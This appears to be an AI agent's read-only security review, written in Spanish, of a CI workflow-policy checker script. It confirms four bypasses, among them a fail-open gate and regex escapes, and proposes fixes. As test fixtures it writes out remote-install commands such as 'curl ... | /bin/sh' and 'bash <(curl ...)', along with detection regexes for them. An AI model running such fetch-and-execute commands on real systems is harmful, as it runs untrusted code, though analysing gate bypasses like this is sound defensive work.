# Chequeo del checker canónico de política de workflows (4 hallazgos de un revisor automático)

Fecha: 7-dic-2026 (escrito 8-dic-2026). Carril: **solo lectura**. No se editó ningún archivo del repo.

- Checker canónico: `tools/security/check-workflow-policy.sh` de `Hefesto-spa/hefesto-scaffold`, rama `origin/develop` (8b0321ca).
  Blob git `ed5936f9e576331c85d65bb20c555164dcbb2b49`, sha256 `dd77136e9630a4fad8026e7ca263a2e0d521178998f7499b01677e873bf8d003`, 167 líneas, modo `100755`.
- Test canónico: `tools/security/check-workflow-policy.test.sh` (blob `2acb3c8d`, 366 líneas).
- Consumidores (copias byte a byte con la misma sha256): 6 carriles abiertos, todos en rama local `bugfix/politica-workflows` **sin push**:
  `calify-fit-politica`, `calify-fit-api-politica`, `hefesto-cotizador-politica`, `hefesto-portal-politica`, `recordatorios-politica`, `hefesto-registro-politica`.
- Verificación propia: se ejecutó el checker canónico sobre fixtures mínimas en `/tmp` (ya borradas) y se contrastó con `actionlint` y con PyYAML 6.0.3. Worktree de lectura: `/home/cesar/ai-worktrees/scaffold-checker-politica-7dic` (creado desde `origin/develop`, sin tocar los worktrees de otros carriles).

---

## 1. Veredicto por hallazgo

### Hallazgo 1 — Security Gate Bypass / Fail-Open: **REAL, y es el material**

Evidencia (código tal como está hoy):

- `.github/workflows/supply-chain.yml:25` → `actions/checkout@3d3c42e5…` **sin `ref:`** (grep de `ref:` en ese archivo: 0 coincidencias). En `pull_request` el checkout por defecto trae el **merge commit del PR**, o sea el código del candidato.
- `.github/workflows/supply-chain.yml:27` → `run: tools/security/check-workflow-policy.sh` — el validador se ejecuta **desde el propio checkout del PR**.
- `.github/workflows/supply-chain.yml:30` → `run: bash tools/security/check-workflow-policy.test.sh` — el test del validador también viene del PR.
- `.github/workflows/preview.yml:24` → `actions/checkout@3d3c42e5…` sin `ref:`; `.github/workflows/preview.yml:29` → `run: tools/security/check-workflow-policy.sh` — mismo patrón.
- `tools/security/check-workflow-policy.sh:1-167` — el script vive en el mismo repo que audita.

Consecuencia: un PR puede modificar `tools/security/check-workflow-policy.sh` (y su `.test.sh`) para que devuelva 0, y el job «Política de workflows» queda verde. El gate es **fail-open por construcción**: el contenido del gate lo controla el candidato.

**Matiz importante (y es lo que el revisor no vio).** El hallazgo es real, pero el impacto depende de si el check es *exigible*, y hoy en el scaffold **no lo es**:

- El ruleset de la org que exige el check es «CI listo obligatorio (org)» (ruleset `28886390`, `source: Hefesto-spa`), y su única condición es `required_status_checks: [{context: "CI listo"}]`.
- El job «Política de workflows» del scaffold vive en `supply-chain.yml`, **no** en `ci.yml`. El agregador «CI listo» está en `.github/workflows/ci.yml:586-589` con `needs: [estatico, tests, seguridad, e2e, secretos]` — **el job de política no está en esa lista**. Por tanto, en `hefesto-scaffold` el check «Política de workflows» es **informativo, no bloqueante**: aunque el ruleset lo exigiera por nombre, hoy el único check que el ruleset exige es «CI listo», que no lo espera.
- Confirmado con `gh pr checks 251`: aparecen «CI listo» (pass) y «Política de workflows» (pass) como checks **distintos**, en corridas distintas (run `47692844276` vs `47692844307`).
- En los consumidores el wiring es dispar: `calify-fit-politica/.github/workflows/ci.yml:48` (`needs: [build, politica]`) y `hefesto-portal-politica/.github/workflows/ci.yml:524` (`needs: […, politica]`) **sí** lo incluyen en «CI listo»; `calify-fit-api-politica`, `hefesto-cotizador-politica`, `recordatorios-politica` y `hefesto-registro-politica` **no** (allí el job vive en `supply-chain.yml`/`preview.yml` o no hay agregador).

Es decir: el bypass del hallazgo 1 **solo importa donde el check se chains a «CI listo»**, y aun en esos casos el validador sigue viniendo del PR.

### Hallazgo 2 — Improper YAML Parsing (clave de evento quoted): **REAL, pero de impacto bajo**

Evidencia: `tools/security/check-workflow-policy.sh:38`

```
if grep -Eq "${on_re}.*pull_request_target|^[[:space:]]+pull_request_target:" "$workflow"; then
```

con `on_re` en la línea 15 (`^([\"']?on[\"']?|true):`). El regex solo reconoce `pull_request_target:` **sin comillas** y con la forma de bloque. Escapes reproducidos:

| Fixture | Checker | actionlint | PyYAML |
|---|---|---|---|
| `"on":` + `"pull_request_target":` (comillas en ambos) | **rc=0 (no detecta)** | rc=0 (workflow válido) | clave `on` → evento `pull_request_target` |
| `on:` + `"pull_request_target":` (solo el evento entre comillas) | **rc=0 (no detecta)** | rc=0 | idem |
| `on: {pull_request_target: null}` (flow) | rc=1 (**detecta**) | rc=0 | idem |
| `on:` + `pull_request_target: {}` | rc=1 (**detecta**) | rc=0 | idem |
| `on:` + `pull_request_target:` a 2 espacios | rc=1 (**detecta**) | rc=0 | idem |

Control: `actionlint` **sí** rechaza `pull_request_targetz:` («unknown Webhook event»), así que la diferencia entre lo que detecta y lo que no es del checker, no de actionlint.

Conclusión: es un bypass **real y demostrable** del trigger peligroso (`pull_request_target` corre con secretos del repo base). Pero la severidad es MEDIA-BAJA: el `pull_request_target` en un workflow ya es visible en el diff y hay revisión humana; además el checker está pensado como red de seguridad, no como parser.

### Hallazgo 3 — Third-Party Unpinned / bypass: **REAL (parcialmente), con un matiz que corrige al revisor**

Evidencia: `tools/security/check-workflow-policy.sh:30-36`

```
ref="${action##*@}"
if [[ ! "$ref" =~ ^[0-9a-f]{40}$ ]; then …
done < <(grep -Eho 'uses:[[:space:]]*[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[A-Za-z0-9._/-]+' "$workflow" | sed -E '…')
```

Lo que el regex de extracción **no** captura (todo verificado con el checker canónico):

| Forma | ¿La ve el regex? | Resultado del checker |
|---|---|---|
| `uses: owner/repo@v1` | sí | rc=1 (falla) ✔ |
| `uses: owner/repo@<40 hex>` | sí | rc=0 ✔ |
| `uses: actions/checkout/sub@v1` (**subdirectorio**) | **no** | **rc=0 (pasa sin SHA)** ✘ |
| `uses: docker://alpine:3.19` (**imagen Docker por tag**) | **no** | **rc=0 (pasa sin digest)** ✘ |
| `uses: ./local-action` | no | rc=0 (correcto: es local) |
| `uses: some/action@<40hex>/extra` | sí (mal parseada) | rc=1 (falla) ✔ |

Confirmación por fragmento: el regex exige `dueño/repo@ref` con **exactamente** un `/` antes de `@`; `docker://` y `owner/repo/sub@` no encajan y se ignoran en silencio.

**Matiz que corrige al revisor:** el «exigir digest de imagen Docker» no es una baja de severidad sino **una función nueva**. Hoy el checker **no cubre imágenes Docker en absoluto** (ni por tag ni por digest) — no es que acepte digest mutable, es que no mira `docker://`. Y no es trivial añadirlo: `docker://alpine@sha256:…` tampoco matchea el regex actual, así que habría que ampliar la extracción y decidir la política (digest obligatorio para `docker://`).

Riesgo residual: un PR puede meter `uses: docker://evil/imagen:latest` y el gate no lo ve. Real, pero el control de esa línea es de nuevo del candidato (ver hallazgo 1).

### Hallazgo 4 — Remote Code Execution / bypass: **REAL, pero es el más débil de los cuatro**

Evidencia: `tools/security/check-workflow-policy.sh:43`

```
if grep -Eq 'curl[^|]*\|[[:space:]]*(ba)?sh|wget[^|]*\|[[:space:]]*(ba)?sh' "$workflow"; then
```

Escapes reproducidos (los cuatro pasan con rc=0):

| Forma | Checker |
|---|---|
| `curl -fsSL https://x/i.sh \| /bin/sh` | **rc=0 (pasa)** ✘ |
| `bash <(curl -fsSL https://x/i.sh)` | **rc=0 (pasa)** ✘ |
| `curl -fsSL https://x/i.sh -o /tmp/i.sh && bash /tmp/i.sh` | **rc=0 (pasa)** ✘ |
| `curl … \| bash` (forma que sí cubre) | rc=1 ✔ |

El revisor acertó los ejemplos. Pero el hallazgo, tal como está redactado, **se attacks a la debilidad del grep y no al riesgo real**: el riesgo de un `curl | sh` en un workflow no es que el checker lo verá, es que **el workflow con `curl | sh` es código ejecutado por el runner del repo**, y su contenido lo elige el PR (hallazgo 1). Es decir, el 4 es un subcaso del 1.

Además, un análisis con AST de shell sobre workflows es desproporcionado: el checker es un script bash de 167 líneas, sin dependencias, que corre en `ubuntu-24.04` sin instalar nada (`.github/workflows/supply-chain.yml:18-27`, `permissions: contents: read`). Introducir un parser de shell (shellcheck ya está en el ecosistema pero como linter, no como parser de AST) rompería la premisa de "cero dependencias".

---

## 2. Cuál es el material

**Confirmo tu lectura: el 1 es el de fondo.** Pero con dos precisiones que cambian el plan:

1. **El 1 no es solo "el validador viene del PR"**: además, en el scaffold el check **no es exigible hoy** (el ruleset solo exige «CI listo» y el job de política no está en su `needs`, `.github/workflows/ci.yml:589`). Arreglar el validador sin encadenarlo al check exigido no cambia nada: el candidato puede seguir pasando su propia revisión.
2. **Los 2-4 no son "aproximaciones que el canonical ya acepta"** — son escapes **demostrables** y no cubiertos por el test canónico (el `.test.sh` no tiene ningún caso con clave de evento entre comillas, con `docker://`, con subdirectorio de action ni con `curl | /bin/sh`). La diferencia es de **gravedad**, no de existencia: los 2-4 solo producen daño si el 1 no está arreglado (o si el revisor humano no mira el diff).

Orden de gravedad real: **1 (crítico como diseño del gate) > 2 (bypass de `pull_request_target`, que sí expone secretos) > 3 > 4**.

---

## 3. Propuesta de arreglo, por hallazgo

### Hallazgo 1 — el material

**Qué haría falta en la práctica.** Tres opciones, de menor a mayor alcance:

**(a) Repo-local, sin tocar la org: obtener el validador del commit de la rama base.**
El job pasa a: `git fetch origin $BASE_SHA` → `git show $BASE_SHA:tools/security/check-workflow-policy.sh > /tmp/validador.sh` → ejecutar `/tmp/validador.sh .` sobre el checkout del candidato. El workflow **sigue**	viniendo del PR (eso no se puede evitar sin org), pero el *contenido del validador* pasa a ser el de la base, que ya está mergeado y revisado.
- Ventaja: se arregla dentro de este carril, sin depender de nadie.
- Límite: el workflow que invoca al validador sigue siendo del PR → un PR puede **borrar el job** o cambiarlo a `exit 0`. El (a) solo protege contra "cambiar el validador", no contra "no correr el validador".
- Coste: bajo. Riesgo: **que el validador de la base sea viejo** (no ve reglas nuevas) — aceptable, es exactamente la semántica de "la política vigente es la de la base".

**(b) Org: reusable workflow controlado por la organización, fijado a sha de 40 caracteres.**
Un `.github/workflows/policy.yml` en un repo de la org (p. ej. un repo dedicado tipo `Hefesto-spa/ci-policy` o el propio scaffold) con `on: workflow_call`, que contiene el checker embebido o lo descarga de un sha fijo. Cada repo lo llama con `uses: Hefesto-spa/ci-policy/.github/workflows/policy.yml@<sha-40>`, y el ruleset lo marca como **required workflow** (GitHub rulesets soportan `required_workflows` con `source: organization`).
- Ventaja: es la única variante donde el candidato **no controla ni el validador ni el workflow que lo invoca**.
- Coste: repo nuevo en la org + reglaset de la org + migración de los 6+ consumidores. **No es de este carril** (ver §4).

**(c) Org: reglaset con required workflow + encadenar el check a «CI listo».**
Independientemente de (b), el ruleset «CI listo obligatorio (org)» debe exigir **también** el check de política, o el job debe entrar en el `needs` de «CI listo». Hoy, en el scaffold, `supply-chain.yml:18` (job `policy`) es **informativo**.

**Qué would change en los repos que ya consumieron el checker — explícitamente:**

Si el canónico cambia (cualquiera de los arreglos toca el archivo, o un cambio de bytes por rojo de test), **el sha256 `dd77136e…` y el blob `ed5936f9…` dejan de ser válidos** en estos 6 carriles, que tienen la aserción clavada en un test:

| Carril | Archivo que fija el hash |
|---|---|
| `calify-fit-politica` | `tests/ci/politica-workflows.bats:14` + `.superpowers/minimax/politica/verificacion.txt:51` |
| `calify-fit-api-politica` | `tests/politica-workflows.bats:14` + `.superpowers/minimax/politica/verificacion.txt:24` |
| `hefesto-cotizador-politica` | `tools/security/check-workflow-policy.test.sh:14` (`canonico='dd77136e…'`) |
| `hefesto-portal-politica` | `tests/Feature/PoliticaDeWorkflowsTest.php:15` (`POLITICA_WORKFLOWS_SHA256_CANONICO`) + `.superpowers/minimax/politica-r2/verificacion.txt:78` |
| `recordatorios-politica` | `tests/Feature/PoliticaDeWorkflowsTest.php:15` (`CHECKER_POLITICA_CANONICO`) |
| `hefesto-registro-politica` | `tests/politica-workflows.bats:8` (`CANONICO='dd77136e…'`) |

Es decir: **re-copiar el checker byte a byte a los 6 repos y re-verificar** (re-ejecutar el bats/Pest de cada uno y re-anexar `verificacion.txt`), porque el hash esperado está escrito como literal en el test de cada repo. También cambian los `verificacion.txt` que citan el hash.

Nota favorable: los 6 carriles están **sin push** (rama local `bugfix/politica-workflows`, `git log @{u}..HEAD` muestra el commit pendiente en los 6). **Todavía no hay PR abierto**, así que la re-copia se hace antes de publicar y no hay que tocar PRs vivos. Además, el canónico **no está en `main`** todavía: `main` tiene el blob `72a2a4de` (sha256 `9c94d6d4…`, 57 líneas, la versión vieja sin las reglas de timeout/concurrency) y `develop` tiene el `ed5936f9` (167 líneas). El release a `main` aún no ocurrió.

### Hallazgo 2 — clave de evento

Propuesta: **no un parser YAML completo**, sino ampliar la regex para cubrir la forma quoted, que es lo que GitHub realmente acepta. Mínimo aceptable, con test rojo primero:

- Detectar la clave de evento entre comillas: `^[[:space:]]+['\"]?pull_request_target['\"]?:` en el bloque, y `on:.*['\"]pull_request_target['\"]` en la forma de flujo.
- Casos de test en `check-workflow-policy.test.sh`: `"on":` + `"pull_request_target":`, `on:` + `"pull_request_target":`, `on: {"pull_request_target": null}`.
- Riesgo: **bajo**. Coste: bajo. No requiere parser.
- Nota: `actionlint` ya rechaza eventos inexistentes; si el repo adoptara `actionlint` como paso previo en la CI, el caso "evento inválido" ya no pasaría; el caso "evento **válido** pero no detectado" seguiría necesitando el arreglo.

Si se quiere el parseo real: `python3 -I` + PyYAML ya está disponible en los runners (lo usan los tests de `calify-fit-politica/tests/ci/politica-workflows.bats:25`), y PyYAML resuelve `"on"` → `'on'` y `on` → `True` (verificado). El precio es perder el script sin dependencias y el modo "falla cerrado" por indentación que hoy tiene el checker de jobs (`check-workflow-policy.sh:74-91`).

### Hallazgo 3 — `uses:` no pineable

Propuesta: **una etapa nueva y explícita**, no un reemplazo del regex:

1. Extraer **todas** las líneas `uses:` (no solo las que matchean `dueño/repo@ref`) y clasificarlas por forma:
   - `dueño/repo@sha40` → OK.
   - `dueño/repo@tag` / `dueño/repo/branch` → FALLO (ya funciona).
   - `dueño/repo/subdir@sha40` → OK; `dueño/repo/subdir@tag` → **FALLO (nuevo)**.
   - `docker://img@sha256:…` → OK si se exige digest; `docker://img:tag` → **FALLO (nuevo)**.
   - `./ruta/local` → OK (ya funciona).
   - **Cualquier otra forma → FALLO cerrado** (esto es lo que falta hoy: el silencio).
2. Tests: `docker://alpine:3.19`, `docker://alpine@sha256:<64 hex>`, `owner/repo/sub@v1`, `owner/repo/sub@<40hex>`.
- Coste: medio (regex nueva + casos de test). Riesgo: **bajo-medio** — hay que decidir si `docker://` se acepta en el scaffold (hoy no hay ninguna imagen Docker por digest en los workflows del repo, verificado: 0 coincidencias de `docker://` en `origin/develop`). Si el scaffold no usa Docker, la regla entra sin fricción; si aparece después, exige digest desde el día uno.

### Hallazgo 4 — RCE

Propuesta: **no AST de shell**. Recomendación explícita: **ampliar el regex a las formas verificadas y aceptar el residuo documentado**:

- `curl … | /bin/sh`, `| /usr/bin/bash`, `| sh -s --`, `| sudo bash`, `wget … | /bin/sh`.
- `bash <(curl …)`, `sh <(wget …)`.
- `curl … -o f && bash f`, `curl … > f && ./f`.
- Y **documentar el residuo** en `docs/CI-CD-SUPPLY-CHAIN.md` (hoy la salvedad de la línea 21 dice solo «la heurística lee la sangría estándar, no es un parser YAML»; conviene ampliar la lista de salvedades).
- El residuo accepted (base64, `eval`, `python -c` con download, etc.) se documenta, no se cubre.
- Coste: bajo. Riesgo: **bajo**. La cobertura por AST no se justifica: no cambiaría el resultado de seguridad, porque el control real del contenido del workflow es del candidato (hallazgo 1).

---

## 4. Qué NO se puede arreglar aquí (y por qué)

| Qué | Por qué no es de este carril |
|---|---|
| **Ruleset de la org** (exigir «Política de workflows» como required status check, o un `required_workflows` de la org) | Los rulesets visibles son `source: Organization` (`Hefesto-spa`): los crea y los edita quien administra la org (dev-b6/Brain). Además `gh api orgs/Hefesto-spa/rulesets` devuelve **404** con el token actual (falta el scope `admin:org`): desde esta sesión ni siquiera se pueden enumerar los rulesets de la org. |
| **Reusable workflow de la org** (opción b del hallazgo 1) | Implica crear un repo nuevo en `Hefesto-spa` (o sección en el scaffold), publicarlo, y que cada consumidor lo llame con sha. Decisión de **publicación** (carril de la org), no de este repo. |
| **Que la org proteja `.github/workflows/**` con CODEOWNERS + revisión obligatoria** | Los 7 repos revisados (`hefesto-scaffold`, `calify-fit`, `calify-fit-api`, `hefesto-cotizador`, `hefesto-portal`, `hefesto-registro`, `recordatorios-mvp`) **no tienen `.github/CODEOWNERS`**, y el ruleset «develop y main protegidas» tiene `required_approving_review_count: 0` y `require_code_owner_review: false`: **no hay revisión humana obligatoria hoy**. Sin eso, aunque el validador viniera de la base, un PR que borre el job del CI se mergea sin nadie mirando. Esto es política de la org, no del checker. |
| **`required_status_checks` con contexto «Política de workflows»** | Los rulesets actuales solo exigen «CI listo». Añadir el contexto es una operación de la org. |

Lo que **sí** es de este carril: endurecer el checker (2, 3, 4), cambiar el job para que tome el validador de la rama base (1a), **encadenar el job de política al `needs` de «CI listo»** (1c-parcial, dentro de `.github/workflows/ci.yml` del scaffold), y sus tests.

Nota adicional para quien decide: aunque se arreglara el punto 1a, el **preview.yml:29** sigue siendo un vector (checkout del PR sin `ref:`). Si se toca, tocarse ambos.

---

## 5. Recomendación final

**Carril nuevo del scaffold, no urgente, no esperar al #249.**

Razones:

1. **No es urgente.** El riesgo explotable real está bloqueado por dos capas que existen hoy: (a) el único check exigido es «CI listo» y el job de política **no** está en su `needs` (`.github/workflows/ci.yml:589`), así que el bypass del hallazgo 1 no abre ni cierra merge en el scaffold; (b) los rulesets tienen `required_approving_review_count: 0` pero **el merge es de César o de un revisor**, y un workflow con `pull_request_target` o `curl | sh` es visible en el diff. El checker es red de seguridad, no control de acceso.
2. **No esperar al #249.** El #249 del scaffold (paquete sensible: `RLS r5`, `credenciales-r2`, `emisores-datos`, `stepup-mfa-r2`, `llm-privacidad-r2`, `compose-redes-aisladas-r2`) **es de otra clase**: es código de aplicación sensible que espera a Codex (10-dic) y va en el mismo repo. Encadenar el checker ahí mezclaría un cambio de infraestructura de CI con un paquete sensible de RLS/credenciales, y el cambio del checker **rompe las aserciones de hash de los 6 consumidores** (§3), lo que obliga a re-verificar 6 carriles en la misma ventana. **El #249 no lo bloquea y no convieneshares la ventana.**
3. **Sí conviene carril propio**, porque el cambio tiene tres partes separables que conviene no mezclar:
   - **Tarea 1 (arreglo de fondo, la que importa)**: el job de política deja de tomar el validador del checkout del PR → lo toma del commit base (`.github/workflows/supply-chain.yml:25-27` y `.github/workflows/preview.yml:24-29`), **y** el job entra en el `needs` de «CI listo» en `.github/workflows/ci.yml`. Sin la segunda mitad, la primera no cambia nada (el check seguiría sin ser exigible).
   - **Tarea 2**: los tres escapes del checker (clave de evento entre comillas, `uses:` no pineable, formas de instalador remoto) con sus casos de test en `check-workflow-policy.test.sh`, en un commit aparte, porque **cada byte que cambie el sha256 invalida las 6 aserciones de los consumidores**.
   - **Tarea 3**: re-copiar el checker a los 6 consumidores y re-verificar (los 6 están sin push → se hace antes de abrir PR, sin tocar PRs vivos).
4. **Orden correcto de los commits** (por el hash): primero el cambio que **no** altera los bytes del checker (p. ej. mover el job / cambiar cómo se invoca el validador desde la base, o reordenar), después el que **sí** los altera, y al final la re-copia a los 6 consumidores con el sha nuevo. Si se mezclan, la mitad de los consumidores queda con el hash viejo y la mitad con el nuevo, y el barrido se vuelve a repetir.
5. **Pendiente de decisión de César (no bloquea el carril, pero hay que dejarlo escrito)**: quién administra los rulesets de la org y si se abre un repo de la org para el reusable workflow (opción b) o se acepta (a)+(c) parcial. Mientras tanto, el arreglo (a)+(c) local **deja el bypass del contenido** (el PR puede borrar el job) — conviene registrarlo como riesgo aceptado en `docs/CI-CD-SUPPLY-CHAIN.md`, junto con las salvedades nuevas de los hallazgos 2, 3 y 4.

**Verificación que debe acompañar al carril** (patrón ya establecido en `reglas-operativas`): cada cambio de comportamiento con su test rojo primero en `tools/security/check-workflow-policy.test.sh`; `bash tools/security/check-workflow-policy.sh` sobre el repo real al final (ya lo hace la línea 364 del `.test.sh`); y en los 6 consumidores, el bats/Pest que fija el hash.

---

### Nota de alcance

No se modificó ningún archivo. Se creó el worktree de lectura `/home/cesar/ai-worktrees/scaffold-checker-politica-7dic` (rama `feat/checker-politica-7dic`, base `origin/develop`), sin tocar los worktrees de otros carriles. Los fixtures de prueba se hicieron en `/tmp/cwpol` y se eliminaron. No se imprimió ningún secreto ni clave.
